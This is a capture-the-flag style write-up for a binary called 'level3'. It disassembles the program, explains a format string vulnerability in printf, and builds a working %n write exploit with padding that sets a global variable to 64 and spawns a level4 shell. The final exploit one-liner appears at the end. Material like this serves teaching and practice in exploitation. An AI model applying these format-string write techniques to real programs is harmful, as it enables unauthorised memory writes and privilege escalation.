# Assembly Analysis for level3

## 1. `main` Function — Calls `v`

```assembly
0x0804851a <+0>:    push   ebp
0x0804851b <+1>:    mov    ebp,esp
0x0804851d <+3>:    and    esp,0xfffffff0
0x08048520 <+6>:    call   0x80484a4 <v>
0x08048525 <+11>:   leave
0x08048526 <+12>:   ret
```

- `main` does nothing except call a function named `v`.
- The actual logic (and the vulnerability) lives inside `v`.

## 2. `v` Function — `fgets()`, an Unsafe `printf()`, and a Guarded `system()`

```assembly
0x080484a4 <+0>:    push   ebp
0x080484a5 <+1>:    mov    ebp,esp
0x080484a7 <+3>:    sub    esp,0x218
0x080484ad <+9>:    mov    eax,ds:0x8049860
0x080484b2 <+14>:   mov    DWORD PTR [esp+0x8],eax
0x080484b6 <+18>:   mov    DWORD PTR [esp+0x4],0x200
0x080484be <+26>:   lea    eax,[ebp-0x208]
0x080484c4 <+32>:   mov    DWORD PTR [esp],eax
0x080484c7 <+35>:   call   0x80483a0 <fgets@plt>
0x080484cc <+40>:   lea    eax,[ebp-0x208]
0x080484d2 <+46>:   mov    DWORD PTR [esp],eax
0x080484d5 <+49>:   call   0x8048390 <printf@plt>
0x080484da <+54>:   mov    eax,ds:0x804988c
0x080484df <+59>:   cmp    eax,0x40
0x080484e2 <+62>:   jne    0x8048518 <v+116>
0x080484e4 <+64>:   mov    eax,ds:0x8049880
0x080484e9 <+69>:   mov    edx,eax
0x080484eb <+71>:   mov    eax,0x8048600
0x080484f0 <+76>:   mov    DWORD PTR [esp+0xc],edx
0x080484f4 <+80>:   mov    DWORD PTR [esp+0x8],0xc
0x080484fc <+88>:   mov    DWORD PTR [esp+0x4],0x1
0x08048504 <+96>:   mov    DWORD PTR [esp],eax
0x08048507 <+99>:   call   0x80483b0 <fwrite@plt>
0x0804850c <+104>:  mov    DWORD PTR [esp],0x804860d
0x08048513 <+111>:  call   0x80483c0 <system@plt>
0x08048518 <+116>:  leave
0x08048519 <+117>:  ret
```

- `fgets()` reads up to `0x200` (512) bytes into a buffer — length-checked,
  unlike `gets()`, so a classic buffer overflow is not the intended path
  here.
- `printf()` is called with the buffer as its **only** argument:
  ```c
  printf(buf);   // no format string supplied by the program itself
  ```
  This is a **format string vulnerability** — whatever format specifiers the
  user types in `buf` are interpreted by `printf()`.
- After printing, the global variable at `0x804988c` is compared to `0x40`
  (64). If equal, the branch falls through to a `fwrite()` message and a
  `call system@plt`.
- `info variables` identifies the global at `0x804988c` by name:
  ```text
  (gdb) info variables
  0x0804988c  m
  ```
- **Goal:** make `m == 64` using only the format-string input, so `system()`
  executes.

## 3. Confirming the Format String Vulnerability

```text
$ echo "%s" | ./level3
Segmentation fault (core dumped)
```

- `%s` tells `printf()` to treat the next stack value as a pointer and print
  the string at that address. Since no such argument was actually passed,
  `printf()` dereferences garbage data and crashes.

```text
$ echo "%x %x %x %x" | ./level3
200 b7fd1ac0 b7ff37d0 25207825
```

- `%x` prints a stack value as hex **without dereferencing it**, so it's safe
  to use for reconnaissance — this confirms arbitrary stack values can be
  read through the format string.

## 4. Locating the Input Buffer's Position on the Stack

```text
$ echo "BBBB %x %x %x %x %x %x" | ./level3
BBBB 200 b7fd1ac0 b7ff37d0 42424242 20782520 25207825
```

- `"BBBB"` is `0x42424242` in hex. It shows up as the **4th** `%x` output,
  meaning the format string's own input buffer occupies argument position 4
  on the stack as `printf()` sees it.
- This position is what makes a classic format-string write primitive
  possible: placing a target address at the start of the input means that
  same address is available as "argument 4" for later specifiers like `%n`.

## 5. Placing the Target Address

```text
$ python -c "print '\x8c\x98\x04\x08'+'%x %x %x %x'" | ./level3
200 b7fd1ac0 b7ff37d0 804988c
```

- `\x8c\x98\x04\x08` is the address of `m` (`0x0804988c`) in little-endian.
- Placed at the start of the input, it lands at argument position 4 — the
  4th `%x` prints back `804988c`, confirming the address is exactly where
  it needs to be.

## 6. Writing With `%n`

- Unlike `%x`/`%s` (which only read), `%n` **writes**: it stores the number
  of bytes `printf()` has output *so far* into the address given by its
  argument.
- Using `%4$n` targets argument 4 directly (the positional form), instead of
  spelling out `%x %x %x %n`:
  ```text
  python -c "print '\x8c\x98\x04\x08'+'%4$n'" | ./level3
  ```
- At this point, only the 4 address bytes have been printed, so `%4$n` would
  write `4` into `m` — not yet the required `64`.

## 7. Controlling the Written Value

```text
$ python -c 'print "\x8c\x98\x04\x08"+"B"*60+"%4$n"' | ./level3
BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
Wait what?!
```

- `%n` writes the output byte count, so padding the input controls that
  count precisely: `4` (address) + `60` (`B` padding) = `64` bytes printed
  before `%4$n` executes, writing exactly `64` into `m`.
- `m == 64` makes the comparison in `v` succeed, triggering the `fwrite()` +
  `system()` path (`"Wait what?!"` is the `fwrite()` message).

## 8. Execution

```text
$ (python -c 'print "\x8c\x98\x04\x08"+"B"*60+"%4$n"'; cat -) | ./level3
BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
Wait what?!
whoami
level4
```

- `(payload; cat -)` sends the exploit first, then keeps stdin open so
  commands can be typed into the shell `system()` spawns.
- `whoami` confirms the shell runs with `level4` privileges.

## Conclusion

`level3` passes user input directly as `printf()`'s format string, allowing
arbitrary reads (`%x`) and writes (`%n`) to memory. By placing the address
of the global variable `m` at a known argument position and using `%4$n`
with carefully counted padding, the exploit writes the exact value `64` into
`m`, satisfying the check that unlocks `system()` and yields a `level4`
shell.

**Exploit:**
```bash
(python -c 'print "\x8c\x98\x04\x08"+"B"*60+"%4$n"'; cat -) | ./level3
```
